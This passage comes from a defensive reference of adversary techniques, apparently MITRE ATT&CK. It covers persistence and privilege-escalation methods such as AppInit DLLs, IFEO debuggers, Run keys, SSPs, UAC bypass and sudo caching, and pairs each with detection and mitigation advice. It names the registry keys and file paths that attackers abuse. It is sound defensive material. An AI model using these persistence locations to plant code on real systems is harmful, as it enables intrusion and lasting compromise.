Adversaries may establish persistence and/or elevate privileges by executing malicious content triggered by AppInit DLLs loaded into processes. Dynamic-link libraries (DLLs) that are specified in the AppInit_DLLs value in the Registry keys HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Windows or HKEY_LOCAL_MACHINE\Software\Wow6432Node\Microsoft\Windows NT\CurrentVersion\Windows are loaded by user32.dll into every process that loads user32.dll. In practice this is nearly every program, since user32.dll is a very common library.
Similar to Process Injection, these values can be abused to obtain elevated privileges by causing a malicious DLL to be loaded and run in the context of separate processes on the computer. Malicious AppInit DLLs may also provide persistence by continuously being triggered by API activity.
Detect: Registry key modification to AppInit_DLLs value followed by anomalous DLL loading by processes importing user32.dll, especially unsigned or uncommon DLLs, suggesting unauthorized AppInit persistence or privilege escalation.
Prevent:
- Execution Prevention: Adversaries can install new AppInit DLLs binaries to execute this technique.
- Update Software: Upgrade to Windows 8 or later and enable secure boot.
Read more: https://attack.mitre.org/techniques/T1546/010

## T1546.011: Event Triggered Execution: Application Shimming
names: t1546.011; application shimming
Tactic: privilege escalation, persistence
Adversaries may establish persistence and/or elevate privileges by executing malicious content triggered by application shims. The Microsoft Windows Application Compatibility Infrastructure/Framework (Application Shim) was created to allow for backward compatibility of software as the operating system codebase changes over time. For example, the application shimming feature allows developers to apply fixes to applications (without rewriting code) that were created for Windows XP so that they will work with Windows 10.
Detect: Correlated modification of AppCompat registry keys and execution of sdbinst.exe to install custom shim databases.
Prevent:
- User Account Control: Changing UAC settings to "Always Notify" will give the user more visibility when UAC elevation is requested, however, this option will not be popular among users due to the constant UAC interruptions.
- Update Software: Microsoft released an optional patch update - KB3045645 - that will remove the "auto-elevate" flag within the sdbinst.exe.
Read more: https://attack.mitre.org/techniques/T1546/011

## T1546.012: Event Triggered Execution: Image File Execution Options Injection
names: t1546.012; image file execution options injection
Tactic: privilege escalation, persistence
Adversaries may establish persistence and/or elevate privileges by executing malicious content triggered by Image File Execution Options (IFEO) debuggers. IFEOs enable a developer to attach a debugger to an application. When a process is created, a debugger present in an application’s IFEO will be prepended to the application’s name, effectively launching the new process under the debugger (e.g., C:\dbg\ntsd.exe -g notepad.exe).
IFEOs can be set directly via the Registry or in Global Flags via the GFlags tool. IFEOs are represented as Debugger values in the Registry under HKLM\SOFTWARE{\Wow6432Node}\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<executable> where <executable> is the binary on which the debugger is attached.
Detect: Registry key modifications under IFEO paths (e.g., Debugger value set under Image File Execution Options), especially for security-related or accessibility binaries, followed by anomalous process execution with debugger flags or SYSTEM-level access at login.
Read more: https://attack.mitre.org/techniques/T1546/012

## T1546.013: Event Triggered Execution: PowerShell Profile
names: t1546.013; powershell profile
Tactic: privilege escalation, persistence
Adversaries may gain persistence and elevate privileges by executing malicious content triggered by PowerShell profiles. A PowerShell profile (profile.ps1) is a script that runs when PowerShell starts and can be used as a logon script to customize user environments.
PowerShell supports several profiles depending on the user or host program. For example, there can be different profiles for PowerShell host programs such as the PowerShell console, PowerShell ISE or Visual Studio Code. An administrator can also configure a profile that applies to all users and host programs on the local computer.
Adversaries may modify these profiles to include arbitrary commands, functions, modules, and/or PowerShell drives to gain persistence. Every time a user opens a PowerShell session the modified script will be executed unless the -NoProfile flag is used when it is launched.
Detect: Defenders can identify PowerShell profile-based persistence by correlating file creation or modification in known profile locations with subsequent PowerShell process launches that do not use the -NoProfile flag.
Prevent:
- Code Signing: Enforce execution of only signed PowerShell scripts.
- Restrict File and Directory Permissions: Making PowerShell profiles immutable and only changeable by certain administrators will limit the ability for adversaries to easily create user level persistence.
- Software Configuration: Avoid PowerShell profiles if not needed.
Read more: https://attack.mitre.org/techniques/T1546/013

## T1546.014: Event Triggered Execution: Emond
names: t1546.014
Tactic: privilege escalation, persistence
Adversaries may gain persistence and elevate privileges by executing malicious content triggered by the Event Monitor Daemon (emond). Emond is a Launch Daemon that accepts events from various services, runs them through a simple rules engine, and takes action. The emond binary at /sbin/emond will load any rules from the /etc/emond.d/rules/ directory and take action once an explicitly defined event takes place.
The rule files are in the plist format and define the name, event type, and action to take. Some examples of event types include system startup and user authentication. Examples of actions are to run a system command or send an email. The emond service will not launch if there is no file present in the QueueDirectories path /private/var/db/emondClients, specified in the Launch Daemon configuration file at/System/Library/LaunchDaemons/com.apple.emond.plist.
Detect: Detection focuses on identifying unauthorized file creation or modification within /etc/emond.d/rules/ or /private/var/db/emondClients, which indicate attempts to register a malicious emond rule.
Prevent:
- Disable or Remove Feature or Program: Consider disabling emond by removing the Launch Daemon plist file.
Read more: https://attack.mitre.org/techniques/T1546/014

## T1546.015: Event Triggered Execution: Component Object Model Hijacking
names: t1546.015; component object model hijacking
Tactic: privilege escalation, persistence
Adversaries may establish persistence by executing malicious content triggered by hijacked references to Component Object Model (COM) objects. COM is a system within Windows to enable interaction between software components through the operating system. References to various COM objects are stored in the Registry.
Detect: Correlate suspicious registry modifications to known COM object CLSIDs with subsequent DLL loads or unexpected binary execution paths.
Read more: https://attack.mitre.org/techniques/T1546/015

## T1546.016: Event Triggered Execution: Installer Packages
names: t1546.016; installer packages
Tactic: privilege escalation, persistence
Adversaries may establish persistence and elevate privileges by using an installer to trigger the execution of malicious content. Installer packages are OS specific and contain the resources an operating system needs to install applications on a system. Installer packages can include scripts that run prior to installation as well as after installation is complete. Installer scripts may inherit elevated permissions when executed. Developers often use these scripts to prepare the environment for installation, check requirements, download dependencies, and remove files after installation.
Detect: Detection of maintainer scripts (e.g., postinst, preinst) being modified or executed during dpkg or rpm operations.
Read more: https://attack.mitre.org/techniques/T1546/016

## T1546.017: Event Triggered Execution: Udev Rules
names: t1546.017; udev rules
Tactic: persistence, privilege escalation
Adversaries may maintain persistence through executing malicious content triggered using udev rules. Udev is the Linux kernel device manager that dynamically manages device nodes, handles access to pseudo-device files in the /dev directory, and responds to hardware events, such as when external devices like hard drives or keyboards are plugged in or removed. Udev uses rule files with match keys to specify the conditions a hardware event must meet and action keys to define the actions that should follow. Root permissions are required to create, modify, or delete rule files located in /etc/udev/rules.d/, /run/udev/rules.d/, /usr/lib/udev/rules.d/, /usr/local/lib/udev/rules.d/, and /lib/udev/rules.d/. Rule priority is determined by both directory and by the digit prefix in the rule filename.
Detect: Monitor for creation or modification of udev rules files in key directories (/etc/udev/rules.d/, /lib/udev/rules.d/, /usr/lib/udev/rules.d/).
Read more: https://attack.mitre.org/techniques/T1546/017

## T1546.018: Event Triggered Execution: Python Startup Hooks
names: t1546.018; python startup hooks
Tactic: persistence, privilege escalation
Adversaries may achieve persistence by leveraging Python’s startup mechanisms, including path configuration (.pth) files and the sitecustomize.py or usercustomize.py modules. These files are automatically processed during the initialization of the Python interpreter, allowing for the execution of arbitrary code whenever Python is invoked.
Path configuration files are designed to extend Python’s module search paths through the use of import statements. If a .pth file is placed in Python's site-packages or dist-packages directories, any lines beginning with import will be executed automatically on Python invocation. Similarly, if sitecustomize.py or usercustomize.py is present in the Python path, these files will be imported during interpreter startup, and any code they contain will be executed.
Detect: Defender observes unauthorized modification or creation of Python hook files such as .pth, sitecustomize.py, or usercustomize.py in Python site-packages, dist-packages, or user paths.
Read more: https://attack.mitre.org/techniques/T1546/018

## T1547: Boot or Logon Autostart Execution
names: t1547; boot or logon autostart execution
Tactic: persistence, privilege escalation
Adversaries may configure system settings to automatically execute a program during system boot or logon to maintain persistence or gain higher-level privileges on compromised systems. Operating systems may have mechanisms for automatically running a program on system boot or account logon. These mechanisms may include automatically executing programs that are placed in specially designated directories or are referenced by repositories that store configuration information, such as the Windows Registry. An adversary may achieve the same goal by modifying or extending features of the kernel.
Since some boot or logon autostart programs run with higher privileges, an adversary may leverage these to elevate privileges.
Detect: Correlates creation/modification of systemd service files or /etc/init.d scripts with outlier process behavior during boot
Read more: https://attack.mitre.org/techniques/T1547

## T1547.001: Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder
names: t1547.001; registry run keys / startup folder
Tactic: persistence, privilege escalation
Adversaries may achieve persistence by adding a program to a startup folder or referencing it with a Registry run key. Adding an entry to the "run keys" in the Registry or startup folder will cause the program referenced to be executed when a user logs in. These programs will be executed under the context of the user and will have the account's associated permissions level.
The following run keys are created by default on Windows systems:
* HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
* HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce
* HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run
* HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnce
Detect: Correlation of Registry key creation/modification events under known Run/Startup keys with new or unusual binary paths or script-based payloads.
Read more: https://attack.mitre.org/techniques/T1547/001

## T1547.002: Boot or Logon Autostart Execution: Authentication Package
names: t1547.002; authentication package
Tactic: persistence, privilege escalation
Adversaries may abuse authentication packages to execute DLLs when the system boots. Windows authentication package DLLs are loaded by the Local Security Authority (LSA) process at system start. They provide support for multiple logon processes and multiple security protocols to the operating system.
Adversaries can use the autostart mechanism provided by LSA authentication packages for persistence by placing a reference to a binary in the Windows Registry location HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ with the key value of "Authentication Packages"=<target binary>. The binary will then be executed by the system when the authentication packages are loaded.
Detect: Registry modification of the LSA Authentication Packages key followed by LSASS loading a non-standard or unsigned DLL.
Prevent:
- Privileged Process Integrity: Windows 8.1, Windows Server 2012 R2, and later versions, may make LSA run as a Protected Process Light (PPL) by setting the Registry key HKLM\SYSTEM\CurrentControlSet\Control\Lsa\RunAsPPL, which requires all DLLs loaded by LSA to be signed by Microsoft.
Read more: https://attack.mitre.org/techniques/T1547/002

## T1547.003: Boot or Logon Autostart Execution: Time Providers
names: t1547.003; time providers
Tactic: persistence, privilege escalation
Adversaries may abuse time providers to execute DLLs when the system boots. The Windows Time service (W32Time) enables time synchronization across and within domains. W32Time time providers are responsible for retrieving time stamps from hardware/network resources and outputting these values to other network clients.
Time providers are implemented as dynamic-link libraries (DLLs) that are registered in the subkeys of HKEY_LOCAL_MACHINE\System\CurrentControlSet\Services\W32Time\TimeProviders\. The time provider manager, directed by the service control manager, loads and starts time providers listed and enabled under this key at system startup and/or whenever parameters are changed.
Detect: Behavioral correlation of privileged registry key creation under the W32Time TimeProviders path combined with a new DLL written to disk and potential process activity by LocalService.
Prevent:
- Restrict Registry Permissions: Consider using Group Policy to configure and block modifications to W32Time parameters in the Registry.
- Restrict File and Directory Permissions: Consider using Group Policy to configure and block additions/modifications to W32Time DLLs.
Read more: https://attack.mitre.org/techniques/T1547/003

## T1547.004: Boot or Logon Autostart Execution: Winlogon Helper DLL
names: t1547.004; winlogon helper dll
Tactic: persistence, privilege escalation
Adversaries may abuse features of Winlogon to execute DLLs and/or executables when a user logs in. Winlogon.exe is a Windows component responsible for actions at logon/logoff as well as the secure attention sequence (SAS) triggered by Ctrl-Alt-Delete. Registry entries in HKLM\Software\\Wow6432Node\\\Microsoft\Windows NT\CurrentVersion\Winlogon\ and HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\ are used to manage additional helper programs and functionalities that support Winlogon.
Malicious modifications to these Registry keys may cause Winlogon to load and execute malicious DLLs and/or executables. Specifically, the following subkeys have been known to be possibly vulnerable to abuse:
* Winlogon\Notify - points to notification package DLLs that handle Winlogon events
* Winlogon\Userinit - points to userinit.exe, the user initialization program executed when a user logs on
Detect: Monitor Windows Registry modifications to Winlogon keys (Shell, Userinit, Notify) that introduce new executable or DLL paths.
Prevent:
- Execution Prevention: Identify and block potentially malicious software that may be executed through the Winlogon helper process by using application control tools like AppLocker that are capable of auditing and/or blocking unknown DLLs.
- User Account Management: Limit the privileges of user accounts so that only authorized administrators can perform Winlogon helper changes.
Read more: https://attack.mitre.org/techniques/T1547/004

## T1547.005: Boot or Logon Autostart Execution: Security Support Provider
names: t1547.005; security support provider
Tactic: persistence, privilege escalation
Adversaries may abuse security support providers (SSPs) to execute DLLs when the system boots. Windows SSP DLLs are loaded into the Local Security Authority (LSA) process at system start. Once loaded into the LSA, SSP DLLs have access to encrypted and plaintext passwords that are stored in Windows, such as any logged-on user's Domain password or smart card PINs.
The SSP configuration is stored in two Registry keys: HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages and HKLM\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig\Security Packages. An adversary may modify these Registry keys to add new SSPs, which will be loaded the next time the system boots, or when the AddSecurityPackage Windows API function is called.
Detect: Monitor registry modifications to HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages or ...\OSConfig\Security Packages, especially insertions of new DLL entries.
Prevent:
- Privileged Process Integrity: Windows 8.1, Windows Server 2012 R2, and later versions may make LSA run as a Protected Process Light (PPL) by setting the Registry key HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\\RunAsPPL, which requires all SSP DLLs to be signed by Microsoft.
Read more: https://attack.mitre.org/techniques/T1547/005

## T1547.006: Boot or Logon Autostart Execution: Kernel Modules and Extensions
names: t1547.006; kernel modules and extensions
Tactic: persistence, privilege escalation
Adversaries may modify the kernel to automatically execute programs on system boot. Loadable Kernel Modules (LKMs) are pieces of code that can be loaded and unloaded into the kernel upon demand. They extend the functionality of the kernel without the need to reboot the system. For example, one type of module is the device driver, which allows the kernel to access hardware connected to the system.
When used maliciously, LKMs can be a type of kernel-mode Rootkit that run with the highest operating system privilege (Ring 0). Common features of LKM based rootkits include: hiding itself, selective hiding of files, processes and network activity, as well as log tampering, providing authenticated backdoors, and enabling root access to non-privileged users.
Detect: Monitor kernel module load/unload activity via modprobe, insmod, rmmod, or direct manipulation of /lib/modules.
Prevent:
- Privileged Account Management: Limit access to the root account and prevent users from loading kernel modules and extensions through proper privilege separation and limiting Privilege Escalation opportunities.
- User Account Management: Use MDM to disable user's ability to install or approve kernel extensions, and ensure all approved kernel extensions are in alignment with policies specified in com.apple.syspolicy.kernel-extension-policy.
- Antivirus/Antimalware: Common tools for detecting Linux rootkits include: rkhunter, chrootkit, although rootkits may be designed to evade certain detection tools.
- Execution Prevention: Application control and software restriction tools, such as SELinux, KSPP, grsecurity MODHARDEN, and Linux kernel tuning can aid in restricting kernel module loading.
Read more: https://attack.mitre.org/techniques/T1547/006

## T1547.007: Boot or Logon Autostart Execution: Re-opened Applications
names: t1547.007; re-opened applications
Tactic: persistence, privilege escalation
Adversaries may modify plist files to automatically run an application when a user logs in. When a user logs out or restarts via the macOS Graphical User Interface (GUI), a prompt is provided to the user with a checkbox to "Reopen windows when logging back in". When selected, all applications currently open are added to a property list file named com.apple.loginwindow.UUID.plist within the ~/Library/Preferences/ByHost directory. Applications listed in this file are automatically reopened upon the user’s next logon.
Adversaries can establish Persistence by adding a malicious application path to the com.apple.loginwindow.UUID.plist file to execute payloads when a user logs in.
Detect: Unusual modification or creation of loginwindow-related plist files in '~/Library/Preferences/ByHost' correlated with unauthorized application paths and execution upon login.
Prevent:
- Disable or Remove Feature or Program: This feature can be disabled entirely with the following terminal command: defaults write -g ApplePersistence -bool no.
- User Training: Holding the Shift key while logging in prevents apps from opening automatically.
Read more: https://attack.mitre.org/techniques/T1547/007

## T1547.008: Boot or Logon Autostart Execution: LSASS Driver
names: t1547.008; lsass driver
Tactic: persistence, privilege escalation
Adversaries may modify or add LSASS drivers to obtain persistence on compromised systems. The Windows security subsystem is a set of components that manage and enforce the security policy for a computer or domain. The Local Security Authority (LSA) is the main component responsible for local security policy and user authentication. The LSA includes multiple dynamic link libraries (DLLs) associated with various other security functions, all of which run in the context of the LSA Subsystem Service (LSASS) lsass.exe process.
Adversaries may target LSASS drivers to obtain persistence. By either replacing or adding illegitimate drivers (e.g., Hijack Execution Flow), an adversary can use LSA operations to continuously execute malicious payloads.
Detect: Unauthorized creation or modification of DLLs loaded by LSASS, abnormal registry values under LSA extensions, and anomalous DLL load activity into the lsass.exe process context—correlated during boot or logon events.
Prevent:
- Privileged Process Integrity: On Windows 8.1 and Server 2012 R2, enable LSA Protection by setting the Registry key HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Lsa\\RunAsPPL to dword:00000001.
- Credential Access Protection: On Windows 10 and Server 2016, enable Windows Defender Credential Guard to run lsass.exe in an isolated virtualized environment without any device drivers.
- Restrict Library Loading: Ensure safe DLL search mode is enabled HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Control\\Session Manager\\SafeDllSearchMode to mitigate risk that lsass.exe loads a malicious code library.
Read more: https://attack.mitre.org/techniques/T1547/008

## T1547.009: Boot or Logon Autostart Execution: Shortcut Modification
names: t1547.009; shortcut modification
Tactic: persistence, privilege escalation
Adversaries may create or modify shortcuts that can execute a program during system boot or user login. Shortcuts or symbolic links are used to reference other files or programs that will be opened or executed when the shortcut is clicked or executed by a system startup process.
Adversaries may abuse shortcuts in the startup folder to execute their tools and achieve persistence. Although often used as payloads in an infection chain (e.g. Spearphishing Attachment), adversaries may also create a new shortcut as a means of indirection, while also abusing Masquerading to make the malicious shortcut appear as a legitimate program. Adversaries can also edit the target path or entirely replace an existing shortcut so their malware will be executed instead of the intended legitimate program.
Detect: Detection correlates file creation or modification of .lnk (shortcut) files in autostart locations with anomalous parent-child process lineage or unsigned binaries.
Prevent:
- User Account Management: Limit Privileges for Shortcut Creation: While the SeCreateSymbolicLinkPrivilege is not directly related to .lnk file creation, you should still enforce least privilege principles by limiting user rights to create and modify shortcuts, especially in system-critical locations.
- Execution Prevention: Prevents malicious shortcuts or LNK files from executing unwanted code by ensuring only authorized applications and scripts are allowed to run.
- Restrict File and Directory Permissions: Applying strict permissions to directories where shortcuts are stored, such as the startup folder, can prevent unauthorized modifications.
Read more: https://attack.mitre.org/techniques/T1547/009

## T1547.010: Boot or Logon Autostart Execution: Port Monitors
names: t1547.010; port monitors
Tactic: persistence, privilege escalation
Adversaries may use port monitors to run an adversary supplied DLL during system boot for persistence or privilege escalation. A port monitor can be set through the AddMonitor API call to set a DLL to be loaded at startup. This DLL can be located in C:\Windows\System32 and will be loaded and run by the print spooler service, spoolsv.exe, under SYSTEM level permissions on boot.
Alternatively, an arbitrary DLL can be loaded if permissions allow writing a fully-qualified pathname for that DLL to the Driver value of an existing or new arbitrarily named subkey of HKLM\SYSTEM\CurrentControlSet\Control\Print\Monitors. The Registry key contains entries for the following:
* Local Port
* Standard TCP/IP Port
* USB Monitor
* WSD Port
Detect: Detects suspicious registry modifications under HKLM\SYSTEM\CurrentControlSet\Control\Print\Monitors\*\Driver, DLL loads by spoolsv.exe of non-standard or unsigned modules, and abnormal usage of the AddMonitor API by non-installation processes.
Read more: https://attack.mitre.org/techniques/T1547/010

## T1547.012: Boot or Logon Autostart Execution: Print Processors
names: t1547.012; print processors
Tactic: persistence, privilege escalation
Adversaries may abuse print processors to run malicious DLLs during system boot for persistence and/or privilege escalation. Print processors are DLLs that are loaded by the print spooler service, spoolsv.exe, during boot.
Adversaries may abuse the print spooler service by adding print processors that load malicious DLLs at startup. A print processor can be installed through the AddPrintProcessor API call with an account that has SeLoadDriverPrivilege enabled. Alternatively, a print processor can be registered to the print spooler service by adding the HKLM\SYSTEM\\CurrentControlSet or ControlSet001\Control\Print\Environments\\Windows architecture: e.g., Windows x64\Print Processors\\user defined\Driver Registry key that points to the DLL.
Detect: Correlated registry modifications under Print Processors path, followed by DLL file creation within the system print processor directory, and DLL load by spoolsv.exe.
Prevent:
- User Account Management: Limit user accounts that can load or unload device drivers by disabling SeLoadDriverPrivilege.
Read more: https://attack.mitre.org/techniques/T1547/012

## T1547.013: Boot or Logon Autostart Execution: XDG Autostart Entries
names: t1547.013; xdg autostart entries
Tactic: persistence, privilege escalation
Adversaries may add or modify XDG Autostart Entries to execute malicious programs or commands when a user’s desktop environment is loaded at login. XDG Autostart entries are available for any XDG-compliant Linux system. XDG Autostart entries use Desktop Entry files (.desktop) to configure the user’s desktop environment upon user login. These configuration files determine what applications launch upon user login, define associated applications to open specific file types, and define applications used to open removable media.
Detect: Correlation of file creation/modification of .desktop files within XDG autostart directories, followed by execution of processes at user login initiated by the desktop environment.
Prevent:
- Restrict File and Directory Permissions: Restrict write access to XDG autostart entries to only select privileged users.
- User Account Management: Limit privileges of user accounts so only authorized privileged users can create and modify XDG autostart entries.
- Limit Software Installation: Restrict software installation to trusted repositories only and be cautious of orphaned software packages.
Read more: https://attack.mitre.org/techniques/T1547/013

## T1547.014: Boot or Logon Autostart Execution: Active Setup
names: t1547.014; active setup
Tactic: persistence, privilege escalation
Adversaries may achieve persistence by adding a Registry key to the Active Setup of the local machine. Active Setup is a Windows mechanism that is used to execute programs when a user logs in. The value stored in the Registry key will be executed after a user logs into the computer. These programs will be executed under the context of the user and will have the account's associated permissions level.
Adversaries may abuse Active Setup by creating a key under HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\ and setting a malicious value for StubPath. This value will serve as the program that will be executed when a user logs into the computer.
Detect: Multi-event correlation of Registry creation under Active Setup with anomalous execution of processes at user logon.
Read more: https://attack.mitre.org/techniques/T1547/014

## T1547.015: Boot or Logon Autostart Execution: Login Items
names: t1547.015; login items
Tactic: persistence, privilege escalation
Adversaries may add login items to execute upon user login to gain persistence or escalate privileges. Login items are applications, documents, folders, or server connections that are automatically launched when a user logs in. Login items can be added via a shared file list or Service Management Framework. Shared file list login items can be set using scripting languages such as AppleScript, whereas the Service Management Framework uses the API call SMLoginItemSetEnabled.
Detect: Creation or modification of Login Items using AppleScript or Service Management Framework.
Read more: https://attack.mitre.org/techniques/T1547/015

## T1548: Abuse Elevation Control Mechanism
names: t1548; abuse elevation control mechanism
Tactic: privilege escalation
Adversaries may circumvent mechanisms designed to control privilege elevation to gain higher-level permissions. Most modern systems contain native elevation control mechanisms that are intended to limit privileges that a user can perform on a machine. Authorization has to be granted to specific users in order to perform tasks that can be considered of higher risk. An adversary can perform several methods to take advantage of built-in control mechanisms in order to escalate privileges on a system.
Detect: Monitor audit logs for setuid/setgid bit changes, executions where UID ≠ EUID (indicative of sudo or privilege escalation), and high-integrity binaries launched by unprivileged users.
Prevent:
- Execution Prevention: System settings can prevent applications from running that haven't been downloaded from legitimate repositories which may help mitigate some of these issues.
- Operating System Configuration: Applications with known vulnerabilities or known shell escapes should not have the setuid or setgid bits set to reduce potential damage if an application is compromised.
- Update Software: Perform regular software updates to mitigate exploitation risk.
- User Account Control: Although UAC bypass techniques exist, it is still prudent to use the highest enforcement level for UAC when possible and mitigate bypass opportunities that exist with techniques such as DLL.
Read more: https://attack.mitre.org/techniques/T1548

## T1548.001: Abuse Elevation Control Mechanism: Setuid and Setgid
names: t1548.001; setuid and setgid
Tactic: privilege escalation
An adversary may abuse configurations where an application has the setuid or setgid bits set in order to get code running in a different (and possibly more privileged) user’s context. On Linux or macOS, when the setuid or setgid bits are set for an application binary, the application will run with the privileges of the owning user or group respectively. Normally an application is run in the current user’s context, regardless of which user or group owns the application. However, there are instances where programs need to be executed in an elevated context to function properly, but the user running them may not have the specific required privileges.
Detect: Correlation of chmod operations setting setuid/setgid bits followed by privileged process execution (EUID != UID), especially from user-writable or abnormal paths.
Prevent:
- Operating System Configuration: Applications with known vulnerabilities or known shell escapes should not have the setuid or setgid bits set to reduce potential damage if an application is compromised.
Read more: https://attack.mitre.org/techniques/T1548/001

## T1548.002: Abuse Elevation Control Mechanism: Bypass User Account Control
names: t1548.002; bypass user account control
Tactic: privilege escalation
Adversaries may bypass UAC mechanisms to elevate process privileges on a system. Windows User Account Control (UAC) allows a program to elevate its privileges (tracked as integrity levels ranging from low to high) to perform a task under administrator-level permissions, possibly by prompting the user for confirmation. The impact to the user ranges from denying the operation under high enforcement to allowing the user to perform the action if they are in the local administrators group and click through the prompt or allowing them to enter an administrator password to complete the action.
Detect: Detects a multi-event behavior chain involving UAC bypass attempts via known auto-elevated binaries (e.g., eventvwr.exe, sdclt.exe), unauthorized Registry changes to UAC-related keys, and anomalous process execution with elevated privileges but lacking standard parent-child lineage.
Prevent:
- Update Software: Consider updating Windows to the latest version and patch level to utilize the latest protective measures against UAC bypass.
- Audit: Check for common UAC bypass weaknesses on Windows systems to be aware of the risk posture and address issues where appropriate.
- User Account Control: Although UAC bypass techniques exist, it is still prudent to use the highest enforcement level for UAC when possible and mitigate bypass opportunities that exist with techniques such as DLL.
- Privileged Account Management: Remove users from the local administrator group on systems.
Read more: https://attack.mitre.org/techniques/T1548/002

## T1548.003: Abuse Elevation Control Mechanism: Sudo and Sudo Caching
names: t1548.003; sudo and sudo caching
Tactic: privilege escalation
Adversaries may perform sudo caching and/or use the sudoers file to elevate privileges. Adversaries may do this to execute commands as other users or spawn processes with higher privileges.
Detect: Correlate command executions involving 'sudo' with elevated effective user ID (euid=0), especially when tty_tickets is disabled or timestamp_timeout is actively abused.
Prevent:
- Restrict File and Directory Permissions: The sudoers file should be strictly edited such that passwords are always required and that users can't spawn risky processes as users with higher privilege.
- Operating System Configuration: Ensuring that the tty_tickets setting is enabled will prevent this leakage across tty sessions.
- Privileged Account Management: By requiring a password, even if an adversary can get terminal access, they must know the password to run anything in the sudoers file.
Read more: https://attack.mitre.org/techniques/T1548/003

## T1548.004: Abuse Elevation Control Mechanism: Elevated Execution with Prompt
names: t1548.004; elevated execution with prompt
Tactic: privilege escalation
Adversaries may leverage the AuthorizationExecuteWithPrivileges API to escalate privileges by prompting the user for credentials. The purpose of this API is to give application developers an easy way to perform operations with root privileges, such as for application installation or updating. This API does not validate that the program requesting root privileges comes from a reputable source or has been maliciously modified.
Although this API is deprecated, it still fully functions in the latest releases of macOS. When calling this API, the user will be prompted to enter their credentials but no checks on the origin or integrity of the program are made. The program calling the API may also load world writable files which can be modified to perform malicious behavior with elevated privileges.
Detect: Detects abuse of AuthorizationExecuteWithPrivileges API to gain elevated privileges via user credential prompts, typically through invocation of /usr/libexec/security_authtrampoline.
Prevent:
- Execution Prevention: System settings can prevent applications from running that haven't been downloaded through the Apple Store which may help mitigate some of these issues.
Read more: https://attack.mitre.org/techniques/T1548/004

## T1548.005: Abuse Elevation Control Mechanism: Temporary Elevated Cloud Access
names: t1548.005; temporary elevated cloud access
Tactic: privilege escalation
Adversaries may abuse permission configurations that allow them to gain temporarily elevated access to cloud resources. Many cloud environments allow administrators to grant user or service accounts permission to request just-in-time access to roles, impersonate other accounts, pass roles onto resources and services, or otherwise gain short-term access to a set of privileges that may be distinct from their own.
Just-in-time access is a mechanism for granting additional roles to cloud accounts in a granular, temporary manner. This allows accounts to operate with only the permissions they need on a daily basis, and to request additional permissions as necessary. Sometimes just-in-time access requests are configured to require manual approval, while other times the desired permissions are automatically granted.
Detect: Multiple AWS CloudTrail events indicating temporary privilege escalation via PassRole and AssumeRole targeting newly created services or non-interactive infrastructure.
Prevent:
- User Account Management: Limit the privileges of cloud accounts to assume, create, or impersonate additional roles, policies, and permissions to only those required.
Read more: https://attack.mitre.org/techniques/T1548/005

## T1548.006: Abuse Elevation Control Mechanism: TCC Manipulation
names: t1548.006; tcc manipulation
Tactic: privilege escalation
Adversaries can manipulate or abuse the Transparency, Consent, & Control (TCC) service or database to grant malicious executables elevated permissions. TCC is a Privacy & Security macOS control mechanism used to determine if the running process has permission to access the data or services protected by TCC, such as screen sharing, camera, microphone, or Full Disk Access (FDA).
Detect: Unauthorized modification of TCC.db followed by elevated process execution under a trusted parent (e.g., Finder, SystemUIServer) or via launchctl environment override.
Prevent:
- Privileged Account Management: Remove unnecessary users from the local administrator group on systems.
- Audit: Routinely check applications using Automation under Security & Privacy System Preferences.
- Restrict File and Directory Permissions: When using an MDM, ensure the permissions granted are specific to the requirements of the binary.
Read more: https://attack.mitre.org/techniques/T1548/006

## T1550: Use Alternate Authentication Material
names: t1550; use alternate authentication material
Tactic: lateral movement
Adversaries may use alternate authentication material, such as password hashes, Kerberos tickets, and application access tokens, in order to move laterally within an environment and bypass normal system access controls.
Authentication processes generally require a valid identity (e.g., username) along with one or more authentication factors (e.g., password, pin, physical smart card, token generator, etc.). Alternate authentication material is legitimately generated by systems after a user or application successfully authenticates by providing a valid identity and the required authentication factor(s). Alternate authentication material may also be generated during the identity creation process.
Detect: Access tokens or SSH keys used without corresponding login shell or PAM module activity, particularly for remote execution.
Prevent:
- Audit: Perform audits or scans of systems, permissions, insecure software, insecure configurations, etc. to identify potential weaknesses.
- Password Policies: Set and enforce secure password policies for accounts.
- Account Use Policies: Where possible, consider restricting the use of authentication material outside of expected contexts.
- Privileged Account Management: Limit credential overlap across systems to prevent the damage of credential compromise and reduce the adversary's ability to perform Lateral Movement between systems.
Read more: https://attack.mitre.org/techniques/T1550

## T1550.001: Use Alternate Authentication Material: Application Access Token
names: t1550.001; application access token
Tactic: lateral movement
Adversaries may use stolen application access tokens to bypass the typical authentication process and access restricted accounts, information, or services on remote systems. These tokens are typically stolen from users or services and used in lieu of login credentials.
Application access tokens are used to make authorized API requests on behalf of a user or service and are commonly used to access resources in cloud, container-based applications, and software-as-a-service (SaaS).
Detect: Use of AWS STS or GCP IAM APIs to request temporary tokens or federation sessions inconsistent with normal account activity, including from unexpected principals or regions.
Prevent:
- Account Use Policies: Where possible, consider restricting the use of access tokens outside of expected contexts.
- Audit: Administrators should audit all cloud and container accounts to ensure that they are necessary and that the permissions granted to them are appropriate.
- Restrict Web-Based Content: Update corporate policies to restrict what types of third-party applications may be added to any online service or tool that is linked to the company's information, accounts or network (e.g., Google, Microsoft, Dropbox, Basecamp, GitHub).
- Application Developer Guidance: Consider implementing token binding strategies, such as Azure AD token protection or OAuth Proof of Possession, that cryptographically bind a token to a secret.
Read more: https://attack.mitre.org/techniques/T1550/001

## T1550.002: Use Alternate Authentication Material: Pass the Hash
names: t1550.002; pass the hash
Tactic: lateral movement
